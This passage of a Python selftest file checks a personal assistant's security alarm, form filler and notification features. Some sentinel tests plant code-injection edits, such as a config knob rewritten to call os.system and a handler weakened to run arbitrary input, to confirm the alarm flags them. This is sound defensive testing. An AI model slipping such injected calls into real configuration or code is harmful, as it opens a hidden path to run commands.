            check(f"fence: {sf} opens no read (narrower wins, and these "
                  "reach every run)", "allowRead" not in shared)
    except Exception as e:
        check("privacy checks ran", False, repr(e)[:120])

    # ── security alarm: an approval clears what the card shows ──────────
    # The server keeps the sentinel it loaded at start. On 8 Oct a session
    # added watched items while it ran, and her Touch ID approval, taken
    # from that older copy, left them on the card for good. Re-enacted on a
    # throwaway copy (its own approval file), never the real one.
    try:
        import shutil as _sh
        import subprocess as _sp
        import tempfile as _tf
        tmp = _tf.mkdtemp(prefix="sentinel-test-")
        tools = os.path.join(tmp, "brain", "tools")
        os.makedirs(tools)
        _sh.copy(os.path.join(HERE, "sentinel.py"), tools)
        old = sys.path[:]
        saved = sys.modules.pop("sentinel", None)
        sys.path.insert(0, tools)
        try:
            import sentinel as SENT           # the server's copy, loaded once
            check("sentinel test uses its own approval file",
                  SENT.SEEN.startswith(tmp), SENT.SEEN)
            if SENT.SEEN.startswith(tmp):
                SENT.accept("first start")
                p = os.path.join(tools, "sentinel.py")
                with open(p, encoding="utf-8") as f:
                    code = f.read()
                with open(p, "w", encoding="utf-8") as f:
                    f.write(code.replace("FILES = {\n", 'FILES = {\n    "brain/tools/'
                                         'newgate.py": "added while it ran",\n', 1))
                SENT.accept("Touch ID on the page")
                r = _sp.run(
                    [sys.executable, "-c", "import sys; sys.path.insert(0, %r); "
                     "import sentinel; print(len(sentinel.changes()))" % tools],
                    capture_output=True, text=True, timeout=60)
                check("security alarm: approving clears an item added while "
                      "the server ran", r.stdout.strip() == "0",
                      (r.stdout + r.stderr).strip()[-120:])
        finally:
            sys.path[:] = old
            sys.modules.pop("sentinel", None)
            if saved is not None:
                sys.modules["sentinel"] = saved
            _sh.rmtree(tmp, ignore_errors=True)
    except Exception as e:
        check("security alarm test ran", False, repr(e)[:120])

    # ── security alarm: only what matters raises the card (18 Dec) ──────
    # Her ask: "only show me things that really matter and explain why".
    # The 18 Dec card had 22 rows: 16 were entries newly added to the watch
    # list and one was a trip that had only aged out of the log's window.
    # Re-enacted on a throwaway git repo (its own approval file and its own
    # privacy log, in a fresh interpreter so the real log is never read).
    try:
        import json as _js
        import shutil as _sh
        import subprocess as _sp
        import tempfile as _tf
        import sentinel as _SN
        whyless = [w for w in _SN.labels() if not (_SN.WHY.get(w) or "").strip()]
        check("security alarm: every protection says why it matters", not whyless,
              str(whyless[:3]))
        bad = [w for w, s in _SN.WHY.items()
               if "\u2014" in s or "brain/" in s or ".py" in s or len(s) > 140]
        check("security alarm: the why lines keep her copy rules (no em dash, "
              "no file path, short)", not bad, str(bad[:3]))
        # Lower stakes is keyed by exact watch key, never by label, so
        # relabelling a sender can't demote it (Opus review, 18 Dec). The set
        # is pinned here: growing it is a decision, made in this file too.
        ph = "brain/tools/phone.py · "
        check("security alarm: exactly the phone's timing knobs may be lower "
              "stakes", _SN.MINOR_KEYS == {ph + n for n in (
                  "CAP", "QUIET", "HEARD_WINDOW", "is_quiet", "quiet_window",
                  "_may_speak")}, str(sorted(_SN.MINOR_KEYS)))
        check("security alarm: the phone's senders are always checked",
              all(_SN.level_of(ph + n) == "check"
                  for n in ("notify", "_flush", "catch_up", "_send", "on_button"))
              and all(_SN.level_of(k) == "check" for k in _SN.fingerprints()
                      if k not in _SN.MINOR_KEYS))
        check("security alarm: a knob change is numbers and strings only",
              _SN._knob_only(b"CAP = 3\n", b"CAP = 5\n", "CAP")
              and _SN._knob_only(b"QUIET = ('22', 7)\n", b"QUIET = ('23', 8)\n",
                                 "QUIET")
              and not _SN._knob_only(
                  b"CAP = 3\n", b"CAP = __import__('os').system('x') or 3\n", "CAP")
              and not _SN._knob_only(b"def is_quiet():\n    return False\n",
                                     b"def is_quiet():\n    return True\n",
                                     "is_quiet")
              and not _SN._knob_only(
                  b"def _may_speak():\n    return 1\n",
                  b"def _may_speak():\n    import os\n    return 1\n", "_may_speak"))
        check("security alarm: the lower-stakes line claims only numbers and "
              "timing", _SN.WHY["what may message your phone unprompted"]
              == "Changing these numbers changes how often, and at what hours, "
                 "the brain messages your phone.")
        check("security alarm: the morning job and night shift lines read "
              "true on the card that shows them",
              _SN.WHY["the morning job"] == "This runs every morning while nobody "
              "watches, so a bad change here acts before anyone sees it."
              and _SN.WHY["the night shift"] == "This runs every night while "
              "nobody watches, so a bad change here acts before anyone sees it.")
        # The diff shows the node the fingerprint hashes: with two functions
        # of one name, the last (Opus review, 18 Dec: it showed the first).
        dup = "def dup():\n    return 1\n\n\ndef dup():\n    return 2\n"
        seg = _SN._segment(dup, "brain/tools/phone.py · dup")
        check("security alarm: the lines shown are the lines hashed",
              "return 2" in seg and "return 1" not in seg
              and _SN._approved_hash(dup.encode(), "brain/tools/phone.py", "dup")
              == _SN._sha(seg.encode()), seg)
        # The card's heading counts protections, one per fold.
        import build as _BD
        g1 = {"what": "the morning job", "why": "w", "level": "check",
              "kind": "code", "label": "", "parts": [], "unexplained": False,
              "uncommitted": False, "added": 1, "removed": 0, "when": "",
              "where": [], "newly": [], "new_code": [], "watched_late": False,
              "gone": []}
        real = _SN.details
        try:
            _SN.details = lambda: {"since": "", "items": [g1], "minor": []}
            h1 = _BD.security_card()
            _SN.details = lambda: {"since": "", "items": [g1, dict(g1)],
                                   "minor": [dict(g1)]}
            h2 = _BD.security_card()
        finally:
            _SN.details = real
        check("security alarm: the heading counts protections",
              "<h2>1 protection to check</h2>" in h1
              and "<h2>2 protections to check</h2>" in h2
              and "Lower stakes: 1 protection<" in h2, h1[:200])
        tmp = _tf.mkdtemp(prefix="sentinel-bar-")
        tools = os.path.join(tmp, "brain", "tools")
        os.makedirs(tools)
        for f in ("sentinel.py", "privacy_log.py"):
            _sh.copy(os.path.join(HERE, f), tools)
        src = {
            "run_policy.py": "def fence(x):\n    return x + 1\n",
            # A watched method: its text is indented, so it must be dedented
            # (or taken from the whole file's tree) before comparing.
            "serve.py": ("class H:\n    def request_is_own(self):\n"
                         "        '''Own.\n\nkept at column 0'''\n"
                         "        return self.a == 1\n"),
            "phone.py": ("def notify(t):\n    return t\n\n\n"
                         "def on_button(b):\n    return b\n\n\n"
                         "def is_quiet():\n    return False\n\n\nCAP = 3\n"),
        }
        for f, s in src.items():
            with open(os.path.join(tools, f), "w", encoding="utf-8") as fh:
                fh.write(s)
        g = ["git", "-C", tmp, "-c", "user.name=t", "-c", "user.email=t@t",
             "-c", "commit.gpgsign=false"]
        env = dict(os.environ, GIT_COMMITTER_DATE="2026-01-01T00:00:00",
                   GIT_AUTHOR_DATE="2026-01-01T00:00:00")
        _sp.run(g[:3] + ["init", "-q"], check=True, capture_output=True)
        _sp.run(g + ["add", "-A"], check=True, capture_output=True)
        _sp.run(g + ["commit", "-qm", "base"], check=True, capture_output=True,
                env=env)
        probe = r'''
import json, os, sys
sys.path.insert(0, %(tools)r)
import sentinel as S
assert S.SEEN.startswith(%(tmp)r)
T = %(tools)r
out = {}
def put(f, s):
    open(os.path.join(T, f), "w").write(s)
def seen(fn):
    d = json.load(open(S.SEEN)); fn(d); json.dump(d, open(S.SEEN, "w"))
def keys():
    return sorted(c["key"] for c in S.changes())
S.accept("test")
out["clean"] = keys()
before = S.fingerprints()["brain/tools/run_policy.py"][0]
put("run_policy.py", "# a note\n\ndef fence( x ):\n    # why\n    return (x + 1)\n")
put("serve.py", "class H:\n    def request_is_own(self):\n        \'\'\'Own.\n\nkept at column 0\'\'\'\n        # a comment\n\n        return self.a == 1\n")
out["moved"] = S.fingerprints()["brain/tools/run_policy.py"][0] != before
out["comments"] = keys()
put("run_policy.py", "def fence(x):\n    return x + 2\n")
put("serve.py", "class H:\n    def request_is_own(self):\n        \'\'\'Own.\n\nkept at column 0\'\'\'\n        return self.a != 1\n")
out["token"] = keys()
put("run_policy.py", "def fence(x):\n    return x + 1\n")
put("serve.py", %(serve)r)
seen(lambda d: d["hashes"].pop("brain/tools/phone.py · on_button"))
ch = S.changes()
out["newly"] = [(c["key"], c.get("newly")) for c in ch]
seen(lambda d: d["hashes"].update({"brain/tools/sentinel.py": "0" * 16}))
out["newly_on_me"] = [(c["key"], c.get("newly")) for c in S.changes()]
S.accept("test")
PH = %(phone)r
# Newly watched, and edited since her last approval: a real change.
seen(lambda d: d["hashes"].pop("brain/tools/phone.py · on_button"))
put("phone.py", PH.replace("    return b\n", "    return b + 1\n"))
out["late"] = [(c["key"], c["level"], bool(c.get("watched_late"))) for c in S.changes()]
g = [x for x in S.details()["items"] if x["what"] == "starting a run from a phone tap"]
out["late_diff"] = [l for x in g for p in x["parts"] for l in p["diff"] if l.startswith("+")]
put("phone.py", PH)
S.accept("test")
# Newly watched, and not there at her last approval: named, with its lines.
seen(lambda d: d["hashes"].pop("brain/tools/phone.py · _flush"))
put("phone.py", PH + "\n\ndef _flush():\n    return 1\n")
out["brand_new"] = [(c["key"], c.get("newly"), c.get("new_code")) for c in S.changes()]
out["brand_new_card"] = [(x["what"], [(n["name"], n["count"]) for n in x["new_code"]])
                         for x in S.details()["items"]]
put("phone.py", PH)
S.accept("test")
seen(lambda d: d["hashes"].update({"brain/tools/oldgate.py": "1" * 16}))
out["gone"] = [(c["key"], c["label"], c["level"]) for c in S.changes()]
S.accept("test")
at = json.load(open(S.SEEN))["at"]
out["no_log"] = keys()
# Trips: a 30-day record from before 18 Dec, whose older trip aged out.
log = os.path.join(%(tmp)r, "brain", ".privacy-log.jsonl")
T1, T2 = "2026-01-02T03:00:00", "2026-01-03T03:00:00"
L1 = json.dumps({"t": T1, "trip": ["journal"]}) + "\n"
L2 = json.dumps({"t": T2, "trip": ["money"]}) + "\n"
open(log, "w").write(L1 + json.dumps({"t": T2, "p": "x"}) + "\n" + L2)
seen(lambda d: d["hashes"].update({"state:trips": S._sha(("1:" + T2).encode())}))
out["aged"] = keys()
S.accept("test")
open(log, "w").write(L2)
out["cut"] = [(c["key"], bool(c.get("lost")), c["level"]) for c in S.changes()]
os.remove(log)
out["deleted"] = [(c["key"], c["label"]) for c in S.changes()]
out["deleted_card"] = [(g["what"], g["label"]) for g in S.details()["items"]]
open(log, "w").write(L1 + L2)
S.accept("test")
at = json.load(open(S.SEEN))["at"]
open(log, "a").write(json.dumps({"t": "2099-01-01T03:00:00", "trip": ["people"]}) + "\n")
out["trip"] = keys()
out["trip_evidence"] = S._state_evidence("state:trips", at)
S.accept("test")
os.remove(log); os.mkdir(log)
try:
    S.changes(); out["unreadable"] = "no raise"
except OSError as e:
    out["unreadable"] = "raised"
os.rmdir(log)
# Rotation keeps every trip line.
import privacy_log as PL
assert PL.LOG == log
open(log, "w").write(L1 + "".join(json.dumps({"t": T2, "x": i}) + "\n" for i in range(4100)))
PL.MAX_BYTES = 1
PL._append({"t": T2, "x": "last"})
PL.MAX_BYTES = 2000000
kept = open(log).read().splitlines()
out["rotate"] = [len(kept), json.loads(kept[0]).get("trip"), json.loads(kept[-1]).get("x")]
os.remove(log)
S.accept("test")
# Knobs: numbers alone are lower stakes; anything more is checked.
put("phone.py", PH.replace("CAP = 3", "CAP = 5"))
out["minor_changes"] = [(c["key"], c["level"]) for c in S.changes()]
out["minor_alarms"] = len(S.alarms())
d = S.details()
out["minor_card"] = (len(d["items"]), [g["what"] for g in d["minor"]])
put("phone.py", PH.replace("CAP = 3", "CAP = __import__('os').system('x') or 3"))
out["knob_call"] = [(c["key"], c["level"]) for c in S.changes()]
out["knob_call_why"] = [g["why"] for g in S.details()["items"]]
put("phone.py", PH.replace("return False", "return True"))
out["knob_bool"] = [(c["key"], c["level"]) for c in S.changes()]
put("phone.py", PH)
S.accept("test")
put("phone.py", PH.replace("return t\n", "return t * 2\n"))
out["sends"] = [(c["key"], c["what"], c["level"]) for c in S.alarms()]
put("phone.py", PH)
S.accept("test")
# A rename: weaken on_button, call it on_button2, watch the new name.
R = S.REGIONS["brain/tools/phone.py"]
put("phone.py", PH.replace("def on_button(b):\n    return b\n",
                           "def on_button2(b):\n    return run_anything(b)\n"))
S.REGIONS["brain/tools/phone.py"] = {("on_button2" if k == "on_button" else k): v
                                     for k, v in R.items()}
out["rename"] = sorted([c["key"], c["level"], c.get("renamed_from")] for c in S.changes())
out["rename_diff"] = [l for g in S.details()["items"] for p in g["parts"]
                      if p.get("renamed_from") for l in p["diff"] if l[:1] in "+-"]
S.REGIONS["brain/tools/phone.py"] = R
put("phone.py", PH)
S.accept("test")
# The base is the commit she approved at: a commit dated before her
# approval and merged after must not pass for it.
out["has_head"] = bool(json.load(open(S.SEEN)).get("head"))
put("phone.py", PH.replace("    return b\n", "    return run_anything(b)\n"))
import subprocess
G = ["git", "-C", %(tmp)r, "-c", "user.name=t", "-c", "user.email=t@t",
     "-c", "commit.gpgsign=false"]
subprocess.run(G + ["commit", "-qam", "made elsewhere"], check=True,
               env=dict(os.environ, GIT_COMMITTER_DATE="2026-01-01T00:00:01",
                        GIT_AUTHOR_DATE="2026-01-01T00:00:01"))
seen(lambda d: d["hashes"].pop("brain/tools/phone.py · on_button"))
def late():
    g = [x for x in S.details()["items"] if x["what"] == "starting a run from a phone tap"]
    return ([(c["key"], bool(c.get("watched_late"))) for c in S.changes()],
            [l for x in g for p in x["parts"] for l in p["diff"] if l.startswith("+")],
            any(p.get("unsure_base") for x in g for p in x["parts"]))
out["merged"] = late()
seen(lambda d: d.pop("head"))
out["legacy"] = late()
# Git failing, or no base, never reads as "unchanged" or "brand new".
# A recorded commit git no longer has falls back to the guessed base, so the
# card keeps its approve button and shows everything in full.
seen(lambda d: d.update({"head": "f" * 40}))
try:
    out["bad_head"] = late()
except S.GitError:
    out["bad_head"] = "raised"
seen(lambda d: (d.pop("head"), d.update({"at": "2000-01-01T00:00:00"})))
try:
    S.changes(); out["no_base"] = "no raise"
except S.GitError:
    out["no_base"] = "raised"
S._SHOWN.clear()
out["absent"] = S._show("HEAD", "brain/tools/nothere.py")
real = S._git_run
class Bad:
    returncode, stdout = 128, b""
S._git_run = lambda a, text=False: Bad()
try:
    S._show("HEAD", "brain/tools/phone.py"); out["git_fail"] = "no raise"
except S.GitError:
    out["git_fail"] = "raised"
S._git_run = real
print(json.dumps(out))
''' % {"tools": tools, "tmp": tmp, "serve": src["serve.py"],
       "phone": src["phone.py"]}
        try:
            r = _sp.run([sys.executable, "-c", probe], capture_output=True,
                        text=True, timeout=120, cwd=tmp)
            res = _js.loads(r.stdout.strip().splitlines()[-1]) if r.stdout.strip() else {}
            err = (r.stderr or "").strip()[-160:]
            rp, sv = "brain/tools/run_policy.py", "brain/tools/serve.py · request_is_own"
            check("security alarm: the bar test ran", bool(res), err)
            if res:
                check("security alarm: clean after approving", res["clean"] == [],
                      str(res["clean"]))
                check("security alarm: comments, blank lines and layout raise "
                      "nothing (a file and a method)",
                      res["moved"] and res["comments"] == [], str(res["comments"]))
                check("security alarm: a one-token edit is still a change",
                      res["token"] == sorted([rp, sv]), str(res["token"]))
                check("security alarm: a newly watched entry is not its own change",
                      len(res["newly"]) == 1 and res["newly"][0][0] == "watch:new"
                      and res["newly"][0][1] == ["starting a run from a phone tap"],
                      str(res["newly"]))
                check("security alarm: what is newly watched rides on this file's "
                      "own change", res["newly_on_me"] == [
                          ["brain/tools/sentinel.py",
                           ["starting a run from a phone tap"]]],
                      str(res["newly_on_me"]))
                ob = "brain/tools/phone.py · on_button"
                check("security alarm: a newly watched entry edited since her "
                      "approval is a real change, with its diff",
                      res["late"] == [[ob, "check", True]]
                      and res["late_diff"] == ["+    return b + 1"],
                      str(res["late"]) + str(res["late_diff"]))
                check("security alarm: newly watched code that did not exist "
                      "is named on the alarm's row with its lines, not a row",
                      res["brand_new"] == [["watch:new",
                                            ["what the brain sends to your phone "
                                             "on its own"],
                                            ["brain/tools/phone.py · _flush"]]]
                      and res["brand_new_card"] == [["this alarm", [["_flush", 2]]]],
                      str(res["brand_new"]) + str(res["brand_new_card"]))
                check("security alarm: a watch that disappeared is reported",
                      res["gone"] == [["brain/tools/oldgate.py",
                                       "no longer watched: brain/tools/oldgate.py",
                                       "check"]], str(res["gone"]))
                check("security alarm: a brain that never had a trips log "
                      "stays quiet", res["no_log"] == [], str(res["no_log"]))
                check("security alarm: a trip from before the approval raises "
                      "nothing, nor one ageing out of the old 30-day count",
                      res["aged"] == [], str(res["aged"]))
                check("security alarm: a trips log cut short is its own item",
                      res["cut"] == [["state:trips", True, "check"]], str(res["cut"]))
                check("security alarm: a deleted trips log is shown, never quiet",
                      res["deleted"] == [["state:trips",
                                          "lost entries since you last approved"]]
                      and res["deleted_card"] == [["the record of what runs opened",
                                                   "lost entries since you last "
                                                   "approved"]],
                      str(res["deleted"]) + str(res["deleted_card"]))
                check("security alarm: a new trip does, and names it",
                      res["trip"] == ["state:trips"]
                      and any("people.md" in x for x in res["trip_evidence"])
                      and not any("No trips" in x for x in res["trip_evidence"]),
                      str(res["trip"]) + str(res["trip_evidence"]))
                check("security alarm: a trips log that can't be read stops the "
                      "check", res["unreadable"] == "raised", res["unreadable"])
                check("security alarm: the log's rotation keeps every trip",
                      res["rotate"] == [4002, ["journal"], "last"], str(res["rotate"]))
                cap = "brain/tools/phone.py · CAP"
                check("security alarm: a knob's number alone raises no alarm but "
                      "rides on the card's data",
                      res["minor_changes"] == [[cap, "minor"]]
                      and res["minor_alarms"] == 0
                      and res["minor_card"] == [0, ["what may message your phone "
                                                    "unprompted"]],
                      str(res["minor_changes"]) + str(res["minor_card"]))
                check("security alarm: a knob that now calls something is "
                      "checked, and says it changed more than its numbers",
                      res["knob_call"] == [[cap, "check"]]
                      and res["knob_call_why"] == [_SN.WHY_BEYOND[
                          "what may message your phone unprompted"]]
                      and res["knob_bool"] == [["brain/tools/phone.py · is_quiet",
                                                "check"]],
                      str(res["knob_call"]) + str(res["knob_bool"]))
                check("security alarm: a renamed watch is diffed against its old "
                      "name, not a harmless relabel",
                      res["rename"] == [[ob, "check", None],
                                        [ob + "2", "check", ob]]
                      and "-    return b" in res["rename_diff"]
                      and "+    return run_anything(b)" in res["rename_diff"],
                      str(res["rename"]) + str(res["rename_diff"]))
                check("security alarm: approving records the commit it was at, "
                      "and a commit dated earlier but merged later is diffed",
                      res["has_head"]
                      and res["merged"] == [[[ob, True]],
                                            ["+    return run_anything(b)"], False],
                      str(res["merged"]))
                check("security alarm: an older record without that commit shows "
                      "a newly watched entry in full, never by name only",
                      res["legacy"][0] == [[ob, True]] and res["legacy"][2]
                      and "+    return run_anything(b)" in res["legacy"][1],
                      str(res["legacy"]))
                check("security alarm: an approved commit git no longer has is "
                      "treated as a guessed base, shown in full",
                      res["bad_head"] == res["legacy"] and res["legacy"][2] is True,
                      str(res["bad_head"]))
                check("security alarm: no commit before the approval stops "
                      "the check", res["no_base"] == "raised", res["no_base"])
                check("security alarm: a path not in a commit is told apart "
                      "from git failing",
                      res["absent"] is None and res["git_fail"] == "raised",
                      str(res["absent"]) + res["git_fail"])
                check("security alarm: what the phone is sent is checked, not "
                      "lower stakes", res["sends"] == [[
                          "brain/tools/phone.py · notify",
                          "what the brain sends to your phone on its own", "check"]],
                      str(res["sends"]))
        finally:
            _sh.rmtree(tmp, ignore_errors=True)
    except Exception as e:
        check("security alarm bar test ran", False, repr(e)[:120])

    # ── the form filler (9 Oct): an Ashby form as COLLECT_JS reads it ────
    # One Ashby form was half filled: the CV went into "Autofill from resume",
    # which rewrote the form, and the Yes/No buttons and checkbox list were
    # never read. plan() and take() decide everything short of the browser.
    try:
        import browser_apply as BA
        opt = lambda f, *ts: [{"id": "%so%d" % (f, i), "text": t} for i, t in enumerate(ts)]
        found = [
            {"id": "f0", "type": "file", "label": "Resume", "required": True,
             "context": "Autofill from resume Upload your resume here to autofill"},
            {"id": "f1", "type": "file", "label": "Resume", "required": True,
             "context": "Upload File or drag and drop here"},
            {"id": "f2", "type": "text", "label": "Full Name", "required": True},
            {"id": "f7", "type": "number", "label": "Compensation Expectations",
             "required": True},
            {"id": "f9", "type": "radio", "required": True,
             "label": "Where did you find out about this role?",
             "options": opt("f9", "LinkedIn", "Other")},
            {"id": "f10", "type": "checkboxes", "required": True,
             "label": "What experience do you have with AI? Select all that apply.",
             "options": opt("f10", "None", "I use AI tools", "I have shipped AI")},
            {"id": "f11", "type": "buttons", "required": True,
             "label": "Do you have work authorization?", "options": opt("f11", "Yes", "No")},
            {"id": "f12", "type": "buttons", "required": True,
             "label": "In office 5 days a week?", "options": opt("f12", "Yes", "No")}]
        values, marks, left, ask = BA.plan(found, {"first name": "A", "last name": "B"},
                                           "/tmp/cv.docx")
        BA.take(found, ask, {"f9": "", "f10": ["I use AI tools", "I have shipped AI",
                                               "not an option"],
                             "f11": "Yes", "f12": ""}, values, marks, left)
        check("form filler: the CV skips Ashby's autofill upload",
              "f0" not in values and values.get("f1", ("",))[0] == "file", str(values))
        check("form filler: a checkbox list ticks only real options",
              values.get("f10o1") == ("check", "") and "f10o2" in values
              and "f10o0" not in values, str(values))
        check("form filler: a Yes/No answer presses its button",
              values.get("f11o0") == ("press", ""), str(values))
        check("form filler: a blank required choice is amber on every option",
              all(marks.get(k) == "left" for k in ("f9o0", "f9o1", "f12o0", "f12o1"))
              and marks.get("f7") == "left", str(marks))
    except Exception as e:
        check("form filler test ran", False, repr(e)[:120])

    # ── the open counter (opens.py, 17 Dec) ──────────────────────────────
    try:
        import opens as OP
        with tempfile.TemporaryDirectory() as td:
            op = os.path.join(td, ".opens.json")
            OP.merge({"view:today": 2, "fold:finished": 1, "Tap:Name": 1,
                      "tap:two words": 1, "tap:x/y": 1, "tap:big": 501,
                      "tap:flag": True, "": 1, "a" * 61: 1}, path=op,
                     today="2026-12-17")
            d1 = json.load(open(op, encoding="utf-8"))
            check("opens: a capital, a space, a slash, a bad count are dropped",
                  sorted(d1["k"]) == ["fold:finished", "view:today"], str(d1))
            OP.merge({"view:today": 3}, path=op, today="2026-12-18")
            d2 = json.load(open(op, encoding="utf-8"))
            check("opens: counts merge and the last day moves",
                  d2["k"]["view:today"] == [5, "2026-12-18"]
                  and d2["since"] == "2026-12-17", str(d2))
            OP.merge({f"tap:k{i}": 1 for i in range(200)}, path=op)
            OP.merge({f"tap:m{i}": 1 for i in range(200)}, path=op)
            OP.merge({f"tap:n{i}": 1 for i in range(200)}, path=op)
            OP.merge({"tap:late": 1, "view:today": 1}, path=op)
            d3 = json.load(open(op, encoding="utf-8"))
            check("opens: 600 keys at most, a known key still counts",
                  len(d3["k"]) == 600 and "tap:late" not in d3["k"]
                  and d3["k"]["view:today"][0] == 6, str(len(d3["k"])))
    except Exception as e:
        check("opens test ran", False, repr(e)[:120])

    # ── For you and the bell (17 Dec): temp logs, never her own ─────────
    try:
        import activity as ACT
        import build as BD
        import md as MDq
        import tab_hood as TH
        from datetime import timedelta as _td
        _log, _seen = ACT.LOG, ACT.SEEN
        with tempfile.TemporaryDirectory() as td:
            def _write(lines):
                with open(ACT.LOG, "w", encoding="utf-8") as f:
                    for r in lines:
                        f.write(json.dumps(r) + "\n")
            try:
                ACT.LOG = os.path.join(td, "act.jsonl")
                ACT.SEEN = os.path.join(td, "seen.json")
                _write([
                    {"id": "a1", "at": "2026-12-16T20:09:00", "what": "Work the queue",
                     "by": "auto", "kind": "run", "state": "failed", "end": "2026-12-16T20:10:00"},
                    {"id": "a2", "at": "2026-12-17T01:00:00", "what": "Night shift: /queue",
                     "by": "night", "kind": "run", "state": "done", "end": "2026-12-17T01:05:00"},
                    {"id": "a3", "at": "2026-12-17T02:00:00", "what": "Synced Lumen",
                     "by": "auto", "kind": "sync", "state": "done", "end": "2026-12-17T02:00:05"}])
                check("bell: a failure a later clean run made good, and a background "
                      "sync, do not count", ACT.payload()["unseen"] == 0,
                      str(ACT.payload()["unseen"]))
                _write([
                    {"id": "b1", "at": "2026-12-16T20:09:00", "what": "Work the queue",
                     "by": "auto", "kind": "run", "state": "failed",
                     "end": "2026-12-16T20:10:00",
                     "result": 'API Error: 404 {"type":"not_found_error","message":"model: x"}'}])
                fr = TH.failed_runs({}, ACT.entries())
                check("For you: a lone failed run is one line with Run it again",
                      len(fr) == 1 and fr[0]["t"] == "Work the queue didn't run"
                      and 'data-job="queue"' in fr[0]["html"]
                      and fr[0]["id"] == "runfail:queue:2026-12-16"
                      and ACT.payload()["unseen"] == 1, str([i["t"] for i in fr]))
            finally:
                ACT.LOG, ACT.SEEN = _log, _seen
        _today = date(2026, 12, 17)
        _raw = "Which week suits the Lisbon trip?"
        _q = BD.tray_item(BD._tid("q", MDq.taskkey(_raw)), "answer", _raw, "")
        _new = BD.tray_item("r:2026-12-16-fresh-md", "read", "A fresh one", "")
        _born = BD.tray_born([_q, _new], _today, qtext="# Q\n\n- [ ] " + _raw + "\n",
                             blame={3: _today - _td(days=30)})
        _q["born"] = _born.get(_q["id"])
        _fy = BD.tray_card([_q, _new], today=_today, write=False)
        _old = _fy.split('class="trold"', 1)[-1]
        check("For you: a question last written 30 days ago waits in the one fold's older run",
              'class="trold"' in _fy and f'id="tray-{_q["id"]}"' in _old
              and 'id="tray-r:2026-12-16-fresh-md"' not in _old
              and "Show 1 more<" in _fy and _fy.count("<details class=\"ghost") == 1,
              str(_born))
        # One ranked list, three showing (17 Dec, loop plan 1.4).
        import tab_asks as TA

        def _qi(n, rank, asked):
            i = BD.tray_item(f"q:t{n}", "answer", f"Question {n}", "")
            i["rank"], i["asked"] = rank, asked
            return i
        _mix = [_qi(1, "house", "2026-11-01"), _qi(2, "plan", "2026-12-10"),
                _qi(3, "plan", "2026-12-01"), _qi(4, "dated", "2026-12-16"),
                _qi(5, "house", "2026-10-01"), _qi(6, "plan", "2026-12-15")]
        _rk = TA.rank_items(_mix, _today)
        check("For you: dated first, then plan, then house, oldest first inside a rank",
              [i["id"] for i in _rk] == ["q:t4", "q:t3", "q:t2", "q:t6",
                                         "q:t5", "q:t1"],
              str([i["id"] for i in _rk]))
        check("For you: three questions show and the rest are quiet",
              [bool(i.get("quiet")) for i in _rk]
              == [False] * 3 + [True] * 3, "")
        _dd = TA.rank_items([_qi(n, "dated", f"2026-12-0{n}") for n in range(1, 6)]
                            + [_qi(9, "house", "2026-10-01")], _today)
        check("For you: a dated question is never hidden, even past three",
              not any(i.get("quiet") for i in _dd if i["rank"] == "dated")
              and any(i.get("quiet") for i in _dd), "")
        _fy3 = BD.tray_card(_rk, today=_today, write=False)
        check("For you: the one fold holds the quiet ones under 'None urgent'",
              "Show 3 more" in _fy3 and ">None urgent<" in _fy3
              and _fy3.split("trquiet", 1)[1].count('class="tray ') == 3
              and _fy3.split("trquiet", 1)[0].count('class="tray ') == 3,
              _fy3[:200])
        _fy5 = BD.tray_card(_rk[:1], today=_today, write=False,
                            lead='<div class="sweep">R</div>',
                            tail='<div class="alsodue">D</div>')
        check("For you: Quick replies lead the card and what is due follows the shown lines",
              _fy5.index('class="sweep"') < _fy5.index('class="tray ')
              < _fy5.index('class="alsodue"'), _fy5[:200])
        _dr = [BD.tray_item(f"dr:{n}", "send", f"Draft {n}", "") for n in range(4)]
        _dq = TA.rank_items([_qi(n, "dated", f"2026-12-0{n}") for n in range(1, 6)],
                            _today)
        _fy4 = BD.tray_card(_dr + _dq, today=_today, write=False)
        _shown = _fy4.split('class="ghost trmore', 1)[0]
        check("For you: every dated question shows with four drafts waiting",
              all(f'id="tray-{i["id"]}"' in _shown for i in _dq)
              and _shown.count('id="tray-dr:') == 2
              and "Show 2 more" in _fy4, _shown.count('class="tray '))
        _live = [{"name": "Finances", "tasks": [
            {"done": False, "due_days": 14}, {"done": False, "due_days": None},
            {"done": False, "due_days": 3, "parked": True},
            {"done": True, "due_days": 1}, {"done": False, "due_days": -9}]}]
        check("For you: a reason line from the front's open tasks and nearest date",
              TA.question_why({"front": "finances", "why": ""}, _live, _today)
              == "3 open tasks, one due 31 Dec"
              and TA.question_why({"front": "Finances", "why": "Its own."},
                                  _live, _today) == "Its own."
              and TA.question_why({"front": "", "why": ""}, _live, _today) == ""
              and TA.question_why({"front": "Nowhere", "why": ""}, _live, _today)
              == "", TA.question_why({"front": "finances", "why": ""}, _live, _today))
    except Exception as e:
        check("For you and bell tests ran", False, repr(e)[:160])

    try:
        _update_checks()
    except Exception as e:
        check("update tests ran", False, repr(e)[:160])
    try:
        _review_c_checks()
    except Exception as e:
        check("Batch C review tests ran", False, repr(e)[:160])

    # ── report ───────────────────────────────────────────────────────────
    if FAILURES:
        print(f"selftest: {len(FAILURES)} of {CHECKS} checks FAILED")
        for f in FAILURES:
            print(f"  ✗ {f}")
        return 1
    print(f"selftest: all {CHECKS} checks pass")
    return 0


if __name__ == "__main__":
    sys.exit(run())
